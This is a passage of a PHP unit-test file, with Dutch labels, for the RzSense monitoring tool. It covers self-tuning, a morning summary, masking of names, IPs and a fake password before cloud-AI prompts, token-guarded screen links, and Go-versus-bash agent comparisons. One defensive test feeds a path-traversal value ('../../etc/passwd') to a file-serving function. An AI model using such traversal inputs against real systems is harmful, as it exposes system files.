ok(!SelfTune::on('noise') && !SelfTune::on('fails') && !SelfTune::on('thresh') && !SelfTune::allowed($stA, 'noise'), 'de hoofdschakelaar uit: RzSense past niets zelf aan');
save_setting('self_tune', '1');
save_setting('noise_auto', '0');
save_setting('alert_auto', '1');
ok(!SelfTune::on('noise') && SelfTune::on('fails'), 'alleen ruis dempen uit: de andere soorten blijven werken');
$stSt = SelfTune::state();
ok($stSt['on'] === true && $stSt['noise'] === false && $stSt['changes_30d'] >= 1 && $stSt['undone_30d'] >= 1 && is_array($stSt['manual']), 'overzicht voor de beheerportal: schakelaars en aantallen');
$stRows = ActionLog::list(['source' => 'rzsense', 'days' => 1]);
ok((bool) array_filter($stRows, static fn($r) => $r['kind'] === 'change' && $r['id'] === (int) $stLog['id'] && $r['username'] === 'RzSense'), 'in het logboek staat de aanpassing bij de bron RzSense');
foreach (['self_tune', 'noise_auto', 'alert_auto', 'noise_trial_until', 'advice_day'] as $stI => $stK) {
    save_setting($stK, $stOld[$stI]);
}
q('DELETE FROM change_log WHERE kind = ? AND ref_id IN (?, ?, ?)', ['check', $stA, $stB, $stC]);
q('DELETE FROM advice WHERE ref_id IN (?, ?, ?)', [$stA, $stB, $stC]);
q('DELETE FROM hosts WHERE id = ?', [$stH]);
AdviceHub::forget();

section('Ochtendsamenvatting en Vraag het RzSense (1.335.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('brief-nas', 'nas.thuis.example', 'remote', 1)");
$brH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, target, interval_sec, enabled, status, last_message, problem_since, last_checked) VALUES (?, 'disk', 'Disk /volume1', '/volume1', 60, 1, 2, ?, NOW() - INTERVAL 1 HOUR, NOW())",
    [$brH, '91% vol op 192.0.2.44, zie https://nas.thuis.example/disk en wachtwoord=geheim123']);
$brC = (int) db()->lastInsertId();
$brF = Brief::facts();
$brK = array_column($brF, 'k');
ok(in_array('servers', $brK, true) && in_array('problems', $brK, true) && in_array('problem', $brK, true)
    && !array_filter($brF, static fn($f) => !isset($f['k'], $f['t'], $f['go'], $f['w']) || $f['t'] === ''), 'feiten uit je eigen gegevens: servers, open problemen en elk probleem apart');
ok((bool) array_filter($brF, static fn($f) => $f['k'] === 'problem' && str_contains($f['t'], 'Disk /volume1') && str_contains($f['t'], 'brief-nas') && str_contains($f['t'], 'CRITICAL')), 'een open probleem met server, check en melding');
$brM = Brief::compose($brF);
ok($brM['day'] === date('Y-m-d') && $brM['n'] >= 1 && $brM['n'] <= 5 && str_contains($brM['text'], 'open') && !str_contains($brM['text'], 'CRITICAL:'), 'samenvatting: hooguit vijf zinnen, de zwaarste eerst, zonder de losse details');
ok(Brief::compose([['k' => 'a', 't' => 'Eerst.', 'go' => '', 'w' => 10], ['k' => 'b', 't' => 'Belangrijk.', 'go' => '', 'w' => 90], ['k' => 'c', 't' => 'Detail.', 'go' => '', 'w' => 0]])['text'] === 'Belangrijk. Eerst.',
    'de zwaarste feiten staan vooraan; details zonder gewicht vallen weg');
$brOld = [];
foreach (['morning_on', 'morning_time', 'morning_day', 'morning_sent', 'morning_nl', 'morning_en', 'ai_on', 'ai_provider', 'ai_claude_key', 'ai_claude_model', 'ai_daily', 'ai_budget_month', 'ai_mask'] as $brKey) {
    $brOld[$brKey] = setting($brKey, '');
}
save_setting('morning_on', '1');
save_setting('morning_day', '');
save_setting('morning_time', '23:59');
ok(date('H:i') >= '23:59' || (Brief::cron() === false && Brief::today() === null || setting('morning_nl', '') !== ''), 'vóór het ingestelde tijdstip gebeurt er niets');
save_setting('morning_time', '00:00');
save_setting('morning_nl', '');
save_setting('morning_sent', '');
ok(Brief::cron(false, true) === true && setting('morning_sent', '') === '' && Brief::cron(false, true) === false, 'op het tijdstip één keer per dag gemaakt; tijdens stille uren wacht de melding');
ok(Brief::cron(false, false) === true && setting('morning_sent', '') === date('Y-m-d') && Brief::cron(false, false) === false, 'na de stille uren gaat de melding alsnog uit, één keer');
$brNl = json_decode((string) setting('morning_nl', ''), true);
$brEn = json_decode((string) setting('morning_en', ''), true);
ok(($brNl['day'] ?? '') === date('Y-m-d') && str_contains((string) $brNl['text'], 'probl') && str_contains((string) ($brEn['text'] ?? ''), 'problem') && $brNl['text'] !== $brEn['text'], 'bewaard in het Nederlands en in het Engels');
ok((Brief::today()['text'] ?? '') === $brNl['text'], 'het dashboard krijgt de samenvatting van vandaag');
save_setting('morning_on', '0');
ok(Brief::today() === null && Brief::cron(true) === false, 'uitgezet: geen samenvatting en geen melding');
save_setting('morning_time', 'onzin');
ok(Brief::time() === '07:30', 'een ongeldig tijdstip valt terug op 07:30');
ok(in_array('morning', NotifyRules::SYSINFO, true), 'de melding volgt Systeemmeldingen (kanalen en stille uren)');

// Vraag het RzSense: naar een cloudmodel alleen labels, geen namen, adressen, domeinen of geheimen
save_setting('ai_on', '0');
$brErr = '';
try {
    Brief::ask('waarom is brief-nas traag?', 'unit', static fn() => ['text' => 'x']);
} catch (RuntimeException $e) {
    $brErr = $e->getMessage();
}
ok($brErr !== '', 'zonder AI-sleutel geen antwoord (dan is het een gewone zoekfunctie)');
save_setting('ai_on', '1');
save_setting('ai_provider', 'claude');
save_setting('ai_claude_key', 'test');
save_setting('ai_claude_model', 'test-model');
save_setting('ai_daily', '0');
save_setting('ai_budget_month', '0');
save_setting('ai_mask', '0');   // ook als maskeren bij AI-advies uit staat
$brOld['ai_fallback'] = setting('ai_fallback', '');
save_setting('ai_fallback', '0');
$brSent = [];
$brFake = static function (array $cfg, string $system, string $prompt) use (&$brSent): array {
    $brSent = [$cfg, $system, $prompt];
    preg_match('/Waarom is (server-\d+) traag/', $prompt, $m);
    return ['text' => 'De schijf van ' . ($m[1] ?? '?') . " is bijna vol.\n\nKijk bij Analyse.", 'in' => 100, 'out' => 20, 'ms' => 5];
};
$brA = Brief::ask('Waarom is brief-nas traag? Zie 192.0.2.44 en nas.thuis.example', 'unit', $brFake);
$brP = (string) ($brSent[2] ?? '');
ok($brP !== '' && !str_contains($brP, 'brief-nas') && !str_contains($brP, '192.0.2.44') && !str_contains($brP, 'thuis.example') && !str_contains($brP, 'geheim123')
    && !preg_match('/(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?!\d)/', $brP),
    'naar het cloudmodel gaan geen servernamen, IP-adressen, domeinnamen of wachtwoorden');
ok(str_contains($brP, 'server-') && str_contains($brP, 'ip-1') && str_contains($brP, 'Disk /volume1') && str_contains($brP, '<gegevens>') && (int) $brSent[0]['max_tokens'] <= 700,
    'wel de feiten, met labels, en de checks van de genoemde server');
ok(str_contains($brA['answer'], 'brief-nas') && !preg_match('/server-\d/', $brA['answer']) && $brA['masked'] === true && $brA['cloud'] === true, 'in het antwoord staan de echte namen weer');
ok($brA['facts'] !== [] && (bool) array_filter($brA['facts'], static fn($f) => str_contains($f, 'brief-nas')) && !array_filter($brA['facts'], static fn($f) => str_contains($f, 'geheim123')),
    'de feiten waar het antwoord op gebaseerd is komen mee (zonder geheimen)');
$brRow = q("SELECT * FROM ai_advice WHERE kind = 'ask' ORDER BY id DESC LIMIT 1")->fetch();
ok($brRow && $brRow['status'] === 'done' && $brRow['provider'] === 'claude' && (int) $brRow['tok_in'] === 100 && $brRow['created_by'] === 'unit', 'de vraag telt mee voor het verbruik en de daglimiet');
save_setting('ai_daily', '1');
$brErr = '';
try {
    Brief::ask('nog een vraag over de servers', 'unit', $brFake);
} catch (RuntimeException $e) {
    $brErr = $e->getMessage();
}
ok($brErr !== '', 'de daglimiet geldt ook voor vragen');
$brErr = '';
try {
    Brief::ask('x', 'unit', $brFake);
} catch (RuntimeException $e) {
    $brErr = $e->getMessage();
}
ok($brErr !== '', 'een te korte vraag wordt geweigerd');
$brMap = [];
$brD = Brief::maskDomains('zie mail.example.org en versie 1.2.3 en rzmon-agent.sh en www.example.org/pad', $brMap);
ok(!str_contains($brD, 'example.org') && str_contains($brD, '1.2.3') && str_contains($brD, 'rzmon-agent.sh') && count($brMap) === 2, 'domeinnamen worden labels; een versienummer of bestandsnaam niet');
[$brMk] = Ai::mask('verbinding met 198.51.100.66. En 10.0.0.1, versie 1.2.3.', []);
ok(!str_contains($brMk, '198.51.100.66') && !str_contains($brMk, '10.0.0.1') && str_contains($brMk, '1.2.3'), 'een IP-adres aan het eind van een zin wordt ook gemaskeerd (een versienummer niet)');
ok(str_contains(Brief::system('nl'), 'nooit commando') && str_contains(Brief::system('en'), 'Never give commands'), 'de opdracht aan het model: geen commando\'s, alleen de feiten');
foreach ($brOld as $brKey => $brVal) {
    save_setting($brKey, $brVal);
}
q("DELETE FROM ai_advice WHERE kind = 'ask'");
q('DELETE FROM hosts WHERE id = ?', [$brH]);
AdviceHub::forget();

section('Schermlink (1.337.0)');
$scOld = [];
foreach (['screen_on', 'screen_token', 'screen_lan_only', 'screen_rotate', 'screen_views'] as $scK) {
    $scOld[$scK] = setting($scK, '');
}
save_setting('screen_on', '0');
$scT = Screen::newToken();
ok(preg_match('/^[a-f0-9]{32}$/', $scT) === 1 && !Screen::on() && !Screen::allowed($scT, true), 'standaard uit: ook met de goede sleutel geen toegang');
Screen::save(['on' => true]);
ok(Screen::on() && Screen::lanOnly() && Screen::rotate() === 30 && Screen::views() === ['mon', 'net', 'ids'], 'aangezet: alleen vanaf het eigen netwerk, wisselen elke 30 s, alle schermen');
ok(Screen::allowed($scT, true) && !Screen::allowed($scT, false), 'van binnen wel, van buiten niet');
ok(!Screen::allowed(str_repeat('0', 32), true) && !Screen::allowed('', true) && !Screen::allowed(strtoupper($scT) . 'x', true), 'een verkeerde of misvormde sleutel wordt geweigerd');
Screen::save(['on' => true, 'lan_only' => false, 'rotate' => 3, 'views' => ['ids', 'raar']]);
ok(Screen::allowed($scT, false) && Screen::rotate() === 10 && Screen::views() === ['mon', 'ids'], 'ook van buiten als je dat kiest; wisselen minstens 10 s; Monitoring doet altijd mee');
Screen::save(['on' => true, 'rotate' => 0]);
ok(Screen::rotate() === 0 && Screen::lanOnly(), 'niet wisselen kan; zonder keuze weer alleen het eigen netwerk');
$scNew = Screen::newToken();
ok($scNew !== $scT && !Screen::allowed($scT, true) && Screen::allowed($scNew, true), 'nieuwe link: de oude werkt meteen niet meer');
$scD = Screen::data();
ok(isset($scD['n']['crit'], $scD['n']['warn'], $scD['n']['ok'], $scD['hosts'], $scD['views']) && $scD['total'] === count($scD['hosts'])
    && !array_filter($scD['hosts'], static fn($h) => !isset($h['name'], $h['st'], $h['text']) || !in_array($h['st'], ['ok', 'warn', 'crit', 'unk'], true)), 'gegevens voor het scherm: de stand en de servers');
$scRank = array_map(static fn($h) => ['crit' => 0, 'warn' => 1, 'unk' => 2, 'ok' => 3][$h['st']], $scD['hosts']);
$scSorted = $scRank;
sort($scSorted);
ok($scRank === $scSorted, 'storingen staan vooraan');
ok(!str_contains((string) json_encode($scD), 'token') && !str_contains((string) json_encode($scD), 'address'), 'geen adressen of sleutels in de gegevens van het scherm');
foreach ($scOld as $scK => $scV) {
    save_setting($scK, $scV);
}

section('Proef met de Go-agent (1.339.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-unit', '192.0.2.77', 'agent', 1)");
$goH = (int) db()->lastInsertId();
$goGb = 1073741824.0;
AgentData::put($goH, 'cpu', ['pct' => 12.5, 'load' => [0.4, 0.3, 0.2], 'cores' => 4]);
AgentData::put($goH, 'mem', ['total' => 16 * $goGb, 'avail' => 9 * $goGb, 'swap_total' => 2 * $goGb, 'swap_free' => 2 * $goGb]);
AgentData::put($goH, 'boot', '1795758947');
AgentData::put($goH, 'disk:/', ['total' => 100 * $goGb, 'avail' => 40 * $goGb]);
AgentData::put($goH, 'disk:/data', ['total' => 500 * $goGb, 'avail' => 100 * $goGb]);
$goCore = ['hostname' => 'go-unit', 'boot' => 1795758947, 'cpu' => ['pct' => 15.0, 'load' => [0.5, 0.3, 0.2], 'cores' => 4],
    'mem' => ['total' => 16 * $goGb, 'avail' => 9.1 * $goGb, 'swap_total' => 2 * $goGb, 'swap_free' => 2 * $goGb],
    'disks' => [['mount' => '/', 'total' => 100 * $goGb, 'avail' => 40.2 * $goGb], ['mount' => '/data', 'total' => 500 * $goGb, 'avail' => 100 * $goGb]]];
$goBash = AgentShadow::bashNow($goH);
ok(isset($goBash['cpu'], $goBash['mem'], $goBash['boot']) && count($goBash['disks']) === 2, 'de laatste metingen van de bash-agent om mee te vergelijken');
$goCmp = AgentShadow::compare($goCore, $goBash);
ok(count($goCmp) >= 12 && !array_filter($goCmp, static fn($i) => !$i['ok']), 'gelijke metingen (met een marge voor CPU en vrije ruimte, die op een ander moment gemeten zijn)');
$goBad = $goCore;
$goBad['mem']['total'] = 15.9 * $goGb;
$goBad['cpu']['cores'] = 8;
$goBad['disks'][] = ['mount' => '/boot/efi', 'total' => $goGb, 'avail' => $goGb];
$goBad['disks'][0]['total'] = 99 * $goGb;
$goDiff = array_column(array_filter(AgentShadow::compare($goBad, $goBash), static fn($i) => !$i['ok']), 'k');
sort($goDiff);
ok($goDiff === ['cpu: kernen', 'geheugen: totaal', 'schijf /: grootte', 'schijven: koppelpunten'], 'wat exact hoort te zijn (kernen, grootte, koppelpunten) telt bij elk verschil');
$goSeen = q('SELECT agent_seen, agent_key, agent_version FROM hosts WHERE id = ?', [$goH])->fetch();
$goR = AgentShadow::receive(['id' => $goH], ['agent_version' => '0.8.0', 'bash_version' => '1.123.1', 'took_ms' => 2010, 'core' => $goCore, 'doctor' => []]);
ok($goR['ok'] === true && $goR['same'] === $goR['n'] && $goR['n'] >= 12 && $goR['diffs'] === [], 'een proefronde: alles gelijk');
// 1.369.3: een verschil telt pas als het twee vergelijkingen achter elkaar terugkomt (de agents meten niet tegelijk)
$goR1b = AgentShadow::receive(['id' => $goH], ['agent_version' => '0.8.0', 'core' => $goBad]);
$goS1b = AgentShadow::get($goH)['shadow'];
$goOnce = array_column(array_filter($goS1b['items'], static fn($i) => !empty($i['once'])), 'k');
sort($goOnce);
ok($goR1b['diffs'] === [] && $goS1b['rounds_ok'] === 2 && $goOnce === ['cpu: kernen', 'geheugen: totaal', 'schijf /: grootte', 'schijven: koppelpunten'] && ($goS1b['diff_n'] ?? []) === [],
    'een verschil dat maar één keer voorkomt telt niet (≈), maar wordt onthouden');
$goR2 = AgentShadow::receive(['id' => $goH], ['agent_version' => '0.8.0', 'core' => $goBad, 'doctor' => [['k' => 'timer', 'st' => 'bad', 't' => 'Planning', 'd' => 'loopt niet', 'fix' => 'start hem']]]);
$goS = AgentShadow::get($goH)['shadow'];
ok(count($goR2['diffs']) === 4 && $goS['rounds'] === 3 && $goS['rounds_ok'] === 2 && $goS['pct'] === 66.7 && $goS['streak'] === 0 && ($goS['diff_n']['geheugen: totaal'] ?? 0) === 1
    && $goS['doctor'][0]['k'] === 'timer' && $goS['live'] === true, 'de stand: rondes, hoe vaak gelijk, waar het verschil zat en wat de agent zelf meldde');
[$goT1, $goB1] = AgentShadow::onceIsTiming([['k' => 'a', 'bash' => 1, 'go' => 2, 'ok' => false], ['k' => 'b', 'bash' => 1, 'go' => 1, 'ok' => true]], ['b', 'c']);
ok($goT1[0]['ok'] === true && !empty($goT1[0]['once']) && $goT1[1]['ok'] === true && empty($goT1[1]['once']) && $goB1 === ['c', 'a'],
    'twee keer achter elkaar: nieuw verschil telt nog niet, wat weer gelijk is valt af, wat er deze keer niet bij zat blijft onthouden');
ok(q('SELECT agent_seen, agent_key, agent_version FROM hosts WHERE id = ?', [$goH])->fetch() == $goSeen
    && AgentData::get($goH, 'mem')['total'] == 16 * $goGb && (int) AgentData::raw($goH, 'boot') === 1795758947, 'een proefronde verandert niets aan de gegevens, de sleutel of het contactmoment van de bash-agent');
Paths::cleanAgentData($goH, date('Y-m-d H:i:s', time() + 5));   // 1.357.2: een rapport van de bash-agent ruimt op wat het niet ververste
// 1.410.1: het percentage gaat over de laatste rondes: oude verschillen tellen na een reparatie niet eeuwig mee
ok(AgentShadow::proof(['win' => str_repeat('0', 600) . str_repeat('1', 120)]) === [120, 120] && AgentShadow::proof([]) === [0, 0]
    && AgentShadow::proof(['win' => '0110']) === [4, 2], 'proef: percentage over de laatste rondes');
// 1.410.1: alleen "vertrouwd" verschilt (Go vertrouwt een certificaat dat zelf in de systeemlijst staat): geen verschil
ok(AgentShadow::trustOnly(['rl04', 'RzSense', 100, 1, 100, 'rl04', false, false], ['rl04', 'RzSense', 100, 1, 100, 'rl04', true, false])
    && !AgentShadow::trustOnly(['rl04', 'RzSense', 100, 1, 100, 'rl04', false, false], ['rl04', 'RzSense', 200, 1, 100, 'rl04', true, false])
    && AgentShadow::opensslNoIssuer('unable to get local issuer certificate') && !AgentShadow::opensslNoIssuer('self-signed certificate in certificate chain'),
    'proef: alleen vertrouwd verschilt, en openssl vond alleen geen uitgever');
ok((AgentShadow::get($goH)['shadow']['rounds'] ?? 0) === 3 && AgentData::get($goH, 'goready') !== null, 'de stand van de proef overleeft het opruimen na een rapport van de bash-agent');
AgentData::put($goH, 'mem', ['total' => 16 * $goGb, 'used' => 4 * $goGb]);
q('UPDATE agent_data SET updated_at = NOW() - INTERVAL 10 MINUTE WHERE host_id = ? AND metric <> ?', [$goH, 'shadow']);
$goR3 = AgentShadow::receive(['id' => $goH], ['agent_version' => '0.8.0', 'core' => $goCore]);
$goS3 = AgentShadow::get($goH)['shadow'];
ok($goR3['n'] === 0 && $goS3['rounds'] === 3 && $goS3['skipped'] === 1, 'zonder verse meting van de bash-agent telt een ronde niet mee');
ok(AgentShadow::receive(['id' => $goH], ['core' => ['hostname' => 'x']])['ok'] === false, 'een proefronde zonder metingen wordt geweigerd');
AgentShadow::reset($goH);
ok(AgentShadow::get($goH)['shadow'] === null && is_array(AgentShadow::get($goH)['archs']), 'opnieuw beginnen te tellen');
ok(str_ends_with(AgentShadow::file('arm64'), '/agent-win/dist/rzsense-linux-arm64') && str_ends_with(AgentShadow::file('../../etc/passwd'), 'rzsense-linux-amd64'), 'alleen de bekende bestanden worden geleverd');
ok(str_contains(Stealth::goInstallScript(), "DL_KEY='" . Stealth::dlKey() . "'") && str_contains((string) file_get_contents(SM_ROOT . '/agent/install-rzsense.sh'), 'sig_check "$work/rzsense"'),
    'het installatiescript krijgt de downloadsleutel mee en controleert de handtekening');
q('DELETE FROM hosts WHERE id = ?', [$goH]);

section('Proef met de Go-agent: poorten en diensten (1.340.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-unit2', '192.0.2.78', 'agent', 1)");
$gpH = (int) db()->lastInsertId();
AgentData::put($gpH, 'cpu', ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2]);
AgentData::put($gpH, 'mem', ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0]);
AgentData::put($gpH, 'ports', [['port' => 22, 'addr' => '0.0.0.0', 'proc' => 'sshd'], ['port' => 22, 'addr' => '::', 'proc' => 'sshd'], ['port' => 443, 'addr' => '*', 'proc' => 'nginx'], ['port' => 53, 'addr' => '127.0.0.53%lo', 'proc' => 'systemd-resolve']]);
AgentData::put($gpH, 'service:nginx', 'active');
AgentData::put($gpH, 'service:cloudflared', 'failed');
AgentData::put($gpH, 'service:addon:core_ssh', 'active');   // geen systemd-dienst: telt niet mee
$gpCore = ['cpu' => ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2], 'mem' => ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0], 'disks' => [],
    'ports' => [['port' => 53, 'addr' => '127.0.0.53%lo', 'proc' => 'systemd-resolve'], ['port' => 443, 'addr' => '*', 'proc' => 'nginx'], ['port' => 22, 'addr' => '::', 'proc' => 'sshd'], ['port' => 22, 'addr' => '0.0.0.0', 'proc' => 'sshd']],
    'services' => ['cloudflared' => 'failed', 'nginx' => 'active']];
$gpBash = AgentShadow::bashNow($gpH);
ok(count($gpBash['ports'] ?? []) === 4 && ($gpBash['services']['cloudflared'] ?? '') === 'failed', 'poorten en diensten van de bash-agent om mee te vergelijken');
$gpCmp = array_column(AgentShadow::compare($gpCore, $gpBash), null, 'k');
ok(isset($gpCmp['poorten: lijst'], $gpCmp['poorten: processen'], $gpCmp['diensten: lijst'], $gpCmp['dienst nginx'], $gpCmp['dienst cloudflared'])
    && !array_filter($gpCmp, static fn($i) => !$i['ok']) && !isset($gpCmp['dienst addon:core_ssh']), 'dezelfde poorten (in een andere volgorde), processen en diensten: gelijk');
$gpBad = $gpCore;
$gpBad['ports'][1]['addr'] = '::';                       // 443 op alleen IPv6 in plaats van IPv4 en IPv6 samen
$gpBad['ports'][3]['proc'] = 'dropbear';
$gpBad['services']['cloudflared'] = 'active';
unset($gpBad['services']['nginx']);
$gpBad['services']['extra'] = 'active';
$gpD = array_column(array_filter(AgentShadow::compare($gpBad, $gpBash), static fn($i) => !$i['ok']), null, 'k');
ok(array_keys($gpD) === ['poorten: lijst', 'poorten: processen', 'diensten: lijst', 'dienst cloudflared'] && str_contains($gpD['poorten: lijst']['bash'], '443 *') && str_contains($gpD['poorten: lijst']['go'], '443 ::')
    && str_contains($gpD['poorten: processen']['go'], 'dropbear') && str_contains($gpD['diensten: lijst']['bash'], 'nginx') && str_contains($gpD['diensten: lijst']['go'], 'extra')
    && $gpD['dienst cloudflared']['bash'] === 'failed', 'een ander adres, een ander proces, een ontbrekende dienst en een andere status vallen elk op, met wat er verschilt');
unset($gpCore['ports'], $gpCore['services']);
ok(!array_filter(AgentShadow::compare($gpCore, $gpBash), static fn($i) => str_starts_with($i['k'], 'poort') || str_starts_with($i['k'], 'dienst')), 'een Go-agent zonder poorten en diensten (0.8.0) wordt daar niet op afgerekend');
q('DELETE FROM hosts WHERE id = ?', [$gpH]);

section('Proef met de Go-agent: certificaten en processen (1.341.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-unit3', '192.0.2.79', 'agent', 1)");
$gcH = (int) db()->lastInsertId();
$gcNa = time() + 60 * 86400;
$gcCa = time() + 20 * 86400;
AgentData::put($gcH, 'cpu', ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2]);
AgentData::put($gcH, 'mem', ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0]);
AgentData::put($gcH, 'cert:/etc/ssl/nas.pem', ['cn' => 'nas.voorbeeld', 'issuer' => "Let's Encrypt", 'not_after' => $gcNa, 'verify' => null, 'error' => '', 'chain_n' => 2, 'chain_min' => $gcCa, 'chain_cn' => 'R11']);
AgentData::put($gcH, 'cert:mail.voorbeeld:993', ['cn' => 'mail.voorbeeld', 'issuer' => 'Eigen CA', 'not_after' => $gcNa, 'verify' => 'self-signed certificate in certificate chain', 'error' => '', 'chain_n' => 1, 'chain_min' => $gcNa, 'chain_cn' => 'mail.voorbeeld']);
AgentData::put($gcH, 'cert:weg.voorbeeld:443', ['cn' => '', 'issuer' => '', 'not_after' => null, 'verify' => null, 'error' => 'geen TLS-verbinding: poort dicht (verbinding geweigerd)', 'chain_n' => 0, 'chain_min' => null, 'chain_cn' => '']);
AgentData::put($gcH, 'proc:41', ['n' => 2, 'pids' => '400 401', 'cpu' => 3.3, 'rss' => 50000, 'start' => time() - 900]);
AgentData::put($gcH, 'proc:42', ['n' => 0, 'pids' => '', 'cpu' => 0.0, 'rss' => 0, 'start' => null]);
AgentData::put($gcH, 'proclist', [['cron', 1, 'root', '/usr/sbin/cron -f'], ['nginx', 2, 'root', 'nginx: master'], ['sshd', 1, 'root', 'sshd: /usr/sbin/sshd -D'], ['systemd', 1, 'root', '/sbin/init']]);
$gcCore = ['cpu' => ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2], 'mem' => ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0], 'disks' => [],
    'certs' => [
        ['source' => 'mail.voorbeeld:993', 'cn' => 'mail.voorbeeld', 'issuer' => 'Eigen CA', 'not_after' => $gcNa, 'verify' => 'x509: certificate signed by unknown authority', 'error' => '', 'chain_n' => 1, 'chain_min' => $gcNa, 'chain_cn' => 'mail.voorbeeld'],
        ['source' => '/etc/ssl/nas.pem', 'cn' => 'nas.voorbeeld', 'issuer' => "Let's Encrypt", 'not_after' => $gcNa, 'verify' => null, 'error' => '', 'chain_n' => 2, 'chain_min' => $gcCa, 'chain_cn' => 'R11'],
        ['source' => 'weg.voorbeeld:443', 'cn' => '', 'issuer' => '', 'not_after' => null, 'verify' => null, 'error' => 'geen TLS-verbinding: server onbereikbaar', 'chain_n' => 0, 'chain_min' => null, 'chain_cn' => '']],
    'procs' => ['41' => ['n' => 2, 'pids' => '400 401', 'cpu' => 3.4, 'rss' => 50400, 'start' => time() - 899], '42' => ['n' => 0, 'pids' => '', 'cpu' => 0, 'rss' => 0, 'start' => null]],
    'proc_list' => [['cron', 1, 'root', 'x'], ['nginx', 2, 'root', 'x'], ['sshd', 1, 'root', 'x'], ['systemd', 1, 'root', 'x'], ['sleep', 1, 'root', 'sleep 5']]];
$gcBash = AgentShadow::bashNow($gcH);
ok(count($gcBash['certs'] ?? []) === 3 && count($gcBash['procs'] ?? []) === 2 && count($gcBash['proclist'] ?? []) === 4, 'certificaten, proces-checks en de proceslijst van de bash-agent');
$gcCmp = array_column(AgentShadow::compare($gcCore, $gcBash), null, 'k');
ok(isset($gcCmp['certificaten: lijst'], $gcCmp['certificaat /etc/ssl/nas.pem'], $gcCmp['certificaat mail.voorbeeld:993'], $gcCmp['certificaat weg.voorbeeld:443'], $gcCmp['proces-check #41'], $gcCmp['proces-check #42'], $gcCmp['processen: lijst'])
    && !array_filter($gcCmp, static fn($i) => !$i['ok']), 'gelijk: zelfde certificaat en keten; "niet vertrouwd" en "fout" tellen als ja of nee, ook met een andere tekst; een proces meer of minder is geen verschil');
ok(str_contains($gcCmp['certificaat mail.voorbeeld:993']['go'], 'niet vertrouwd') && str_contains($gcCmp['certificaat /etc/ssl/nas.pem']['bash'], 'keten 2 (R11)') && $gcCmp['proces-check #42']['bash'] === 'draait niet', 'leesbaar: naam, uitgever, vervaldatum, keten en of het vertrouwd is');
$gcBad = $gcCore;
$gcBad['certs'][0]['verify'] = 'ok';                 // de Go-agent vertrouwt wat de bash-agent niet vertrouwt
$gcBad['certs'][1]['issuer'] = 'R11';                // de naam in plaats van de organisatie van de uitgever
$gcBad['certs'][2]['error'] = '';                    // de ene heeft een fout, de andere niet
$gcBad['certs'][] = ['source' => 'extra:443', 'cn' => 'x', 'issuer' => 'y', 'not_after' => $gcNa, 'verify' => 'ok', 'error' => '', 'chain_n' => 1, 'chain_min' => $gcNa, 'chain_cn' => 'x'];
$gcBad['procs']['41']['pids'] = '400';
$gcBad['procs']['41']['n'] = 1;
unset($gcBad['procs']['42']);
$gcBad['proc_list'] = [['heel', 1, '', ''], ['anders', 1, '', ''], ['dan', 1, '', ''], ['de', 1, '', ''], ['bash', 1, '', '']];
$gcD = array_keys(array_column(array_filter(AgentShadow::compare($gcBad, $gcBash), static fn($i) => !$i['ok']), null, 'k'));
sort($gcD);
ok($gcD === ['certificaat /etc/ssl/nas.pem', 'certificaat mail.voorbeeld:993', 'certificaat weg.voorbeeld:443', 'certificaten: lijst', 'proces-check #41', 'proces-check #42', 'processen: lijst'],
    'een andere uitgever, wel of niet vertrouwd, wel of geen fout, een extra bron, een ander aantal processen, een niet gemeten check en een heel andere lijst vallen elk op');
unset($gcCore['certs'], $gcCore['procs'], $gcCore['proc_list']);
ok(!array_filter(AgentShadow::compare($gcCore, $gcBash), static fn($i) => str_starts_with($i['k'], 'certific') || str_starts_with($i['k'], 'proces')), 'een oudere Go-agent zonder certificaten en processen wordt daar niet op afgerekend');
q('DELETE FROM hosts WHERE id = ?', [$gcH]);

section('Proef met de Go-agent: dienstdetails en extra tests (1.342.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-unit4', '192.0.2.80', 'agent', 1)");
$gsH = (int) db()->lastInsertId();
AgentData::put($gsH, 'cpu', ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2]);
AgentData::put($gsH, 'mem', ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0]);
$gsNginx = ['sub' => 'running', 'type' => 'forking', 'pid' => 812, 'restarts' => 0, 'since' => time() - 5000, 'ports' => [80, 443], 'ports_fail' => [], 'manual' => [], 'sockets' => [], 'sockets_fail' => [],
    'probe' => 'http', 'probe_rc' => 0, 'probe_msg' => 'HTTP 200 in 3 ms', 'log_errors' => 0, 'log_last' => '', 'custom_rc' => 0, 'custom_msg' => 'ok', 'hist' => [[time(), 0]]];
AgentData::put($gsH, 'svcinfo:nginx', $gsNginx);
AgentData::put($gsH, 'svcinfo:cloudflared', ['sub' => 'failed', 'hist' => []]);
AgentData::put($gsH, 'svctest:61', ['ok' => true, 'msg' => 'HTTP 200 in 12 ms']);
AgentData::put($gsH, 'svctest:62', ['ok' => false, 'msg' => 'poort 9000 op 127.0.0.1 antwoordt niet']);
AgentData::put($gsH, 'svclist', [['cloudflared', 'failed', 1], ['cron', 'active', 1], ['nginx', 'active', 1], ['sshd', 'active', 1]]);
$gsCore = ['cpu' => ['pct' => 5.0, 'load' => [0.1, 0.1, 0.1], 'cores' => 2], 'mem' => ['total' => 4 * 1073741824, 'avail' => 2 * 1073741824, 'swap_total' => 0, 'swap_free' => 0], 'disks' => [],
    'svc' => ['nginx' => ['sub' => 'running', 'type' => 'forking', 'pid' => 812, 'restarts' => 0, 'since' => time() - 5001, 'ports' => [443, 80], 'ports_fail' => [], 'manual' => [], 'sockets' => [], 'sockets_fail' => [],
